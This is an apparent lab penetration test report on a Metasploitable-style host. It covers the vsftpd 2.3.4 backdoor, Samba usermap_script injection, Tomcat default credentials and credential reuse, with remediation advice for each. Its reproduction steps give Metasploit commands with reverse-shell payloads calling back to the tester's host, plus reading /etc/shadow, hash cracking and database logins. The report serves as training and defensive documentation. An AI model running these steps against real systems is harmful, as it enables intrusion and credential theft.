---
# Penetration Test Report

**Client:** Internal Lab Environment  
**Tester:** LG  
**Date:** 06/05/2026  
**Target:** 192.168.56.102  

---
## Executive Summary

A penetration test was conducted against the target system at 192.168.56.102 on an isolated host-only network. The assessment identified three critical vulnerabilities across FTP, SMB, and web application services. Each vulnerability allows an unauthenticated remote attacker to gain full root-level access to the target system.

Immediate remediation is strongly recommended. The combination of a backdoored FTP server, a command injection flaw in Samba, and default credentials on Apache Tomcat means any attacker on the network segment can fully compromise this host within minutes.

---
## Methodology

This engagement followed a standard penetration testing methodology:

1. **Reconnaissance** - Host discovery and network mapping
2. **Enumeration** - Full TCP port scan with service version detection and OS fingerprinting
3. **Vulnerability Analysis** - Targeted NSE scripts and manual research of identified services
4. **Exploitation** - Active exploitation of confirmed vulnerabilities to demonstrate impact
5. **Post-Exploitation** - Credential harvesting and privilege verification
6. **Reporting** - Documentation of all findings with evidence and remediation guidance

---
## Scope

- **Target IP:** 192.168.56.102
- **Network:** Host-only network (192.168.56.0/24)
- **Engagement Type:** Full penetration test (black box)
- **Rules of Engagement:** All services on the target are in scope. No denial-of-service testing. No lateral movement to other hosts.
- **Tools Used:** Nmap, Metasploit Framework, manual enumeration

---
## Finding 1: vsftpd 2.3.4 Backdoor (CVE-2011-2523)
| Field | Detail |
|-------|--------|
| **Severity** | Critical |
| **CVSS Score** | 10.0 |
| **Affected Service** | FTP (port 21) |
| **CVE** | CVE-2011-2523 |

**Description:**  
The target runs vsftpd 2.3.4, which contains a malicious backdoor introduced into the source code. When a connection is made with a username containing a smiley face ":)", the backdoor opens a shell listener on port 6200. This grants unauthenticated remote root access.

**Evidence:**  
See `evidence/nmap_full.txt` for service version confirmation. Exploitation confirmed root shell (uid=0).

**Reproduction Steps:**
```
msfconsole
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.56.102
set payload cmd/unix/interact
run
```

**Impact:**  
Complete system compromise. An attacker gains immediate root access without any credentials.

**Remediation:**  
- Upgrade vsftpd to the latest stable version from official repositories.
- Verify package integrity using checksums from the official distribution.
- Disable FTP entirely and use SFTP if file transfer is needed.

---
## Finding 2: Samba 3.0.20 usermap_script Command Injection (CVE-2007-2447)
| Field | Detail |
|-------|--------|
| **Severity** | Critical |
| **CVSS Score** | 10.0 |
| **Affected Service** | SMB (ports 139/445) |
| **CVE** | CVE-2007-2447 |

**Description:**  
The target runs Samba 3.0.20-Debian, which is vulnerable to a command injection flaw in the username map script functionality. By sending a specially crafted username containing shell metacharacters, an unauthenticated attacker can execute arbitrary commands as root.

**Evidence:**  
Exploitation confirmed root shell (uid=0). Post-exploitation credential harvesting performed. See `evidence/shadow.txt` for dumped password hashes.

**Reproduction Steps:**  
```
msfconsole
use exploit/multi/samba/usermap_script
set RHOSTS 192.168.56.102
set payload cmd/unix/reverse
set LHOST 192.168.56.101
run
```

Post-exploitation:
```
cat /etc/shadow
```

**Impact:**  
Complete system compromise with credential exposure. Harvested password hashes enable offline cracking and potential lateral movement to other services.

**Remediation:**  
- Upgrade Samba to a version newer than 3.0.25rc3.
- Restrict SMB access using firewall rules to authorized hosts only.
- Disable unused SMB shares and services.

---
## Finding 3: Apache Tomcat Manager Default Credentials
| Field | Detail |
|-------|--------|
| **Severity** | Critical |
| **CVSS Score** | 9.8 |
| **Affected Service** | Apache Tomcat (port 8180) |
| **CVE** | N/A (Misconfiguration) |

**Description:**  
The Apache Tomcat Manager application on port 8180 is accessible with default credentials (tomcat:tomcat). This allows an attacker to deploy arbitrary WAR files, resulting in remote code execution on the server.

**Evidence:**  
Credential brute-force confirmed valid login. WAR payload deployment achieved Meterpreter session with server-level access.

**Reproduction Steps:**
```
msfconsole
use auxiliary/scanner/http/tomcat_mgr_login
set RHOSTS 192.168.56.102
set RPORT 8180
run
```

With credentials confirmed:
```
use exploit/multi/http/tomcat_mgr_upload
set RHOSTS 192.168.56.102
set RPORT 8180
set HttpUsername tomcat
set HttpPassword tomcat
set LHOST 192.168.56.101
run
```

**Impact:**  
Remote code execution. An attacker can deploy malicious applications, access server resources, pivot to internal systems, and potentially compromise the entire network.

**Remediation:**  
- Change all default credentials immediately.
- Restrict access to the Tomcat Manager interface by IP whitelist.
- Disable the Manager application entirely if not required in production.
- Enforce strong password policies for all web administration interfaces.

---
## Finding 4: Credential Reuse Enables Lateral Movement
| Field | Detail |
|-------|--------|
| **Severity** | High |
| **Affected Services** | SSH (22), MySQL (3306) |

**Description:**  
During this phase of the assessment, the `msfadmin` password hash was extracted from the previously obtained `/etc/shadow` file. The full shadow entry was saved and cracked using John the Ripper, which successfully recovered the plaintext password.

With the recovered password, direct SSH access to the target system was achieved without using any exploitation tools. The same credentials were then tested against internal services. MySQL accepted the reused password, confirming that the weak credential was shared across multiple services. PostgreSQL, however, required its own separate `postgres` password (still weak) and did not allow authentication with the cracked `msfadmin` password.

This demonstrated a clear credential‑pivot chain, where a single weak password granted access to multiple critical services.

**Evidence:**  
-   John the Ripper output showing the cracked `msfadmin` password
-   Successful SSH login
-   PostgreSQL authentication prompt rejecting the reused password but accepting weak password
-   PostgreSQL `\l` and MySQL `SHOW DATABASES;` confirming database access

**Reproduction Steps:**  
1.  Extract and save the `msfadmin` hash from `/etc/shadow`.
2.  Crack the hash:
    ```
    john ~/hash.txt
    john --show ~/hash.txt
    ```
3.  Log in via SSH:
    ```
    ssh msfadmin@192.168.56.102
    ```
4.  Test credential reuse against MySQL:
    ```
    mysql -u root -h 127.0.0.1
    SHOW DATABASES;
    ```
5.  Test PostgreSQL access (password not reused, but accepted `postgres`):
    ```
    psql -U postgres -h 127.0.0.1
    \l
    ```

**Impact:**  
A single compromised password granted access to remote shell functionality and the MySQL database service. Even though PostgreSQL required a separate password, the reuse across SSH and MySQL still enabled lateral movement and expanded the attacker's reach within the environment.

**Remediation:**  
-   Enforce unique passwords for each service.
-   Apply strong password policies and regular rotation.
-   Implement centralized credential management.
---

> ← [Back to Home](Home) | [Next → HackTheBox Labs: Responder](Responder)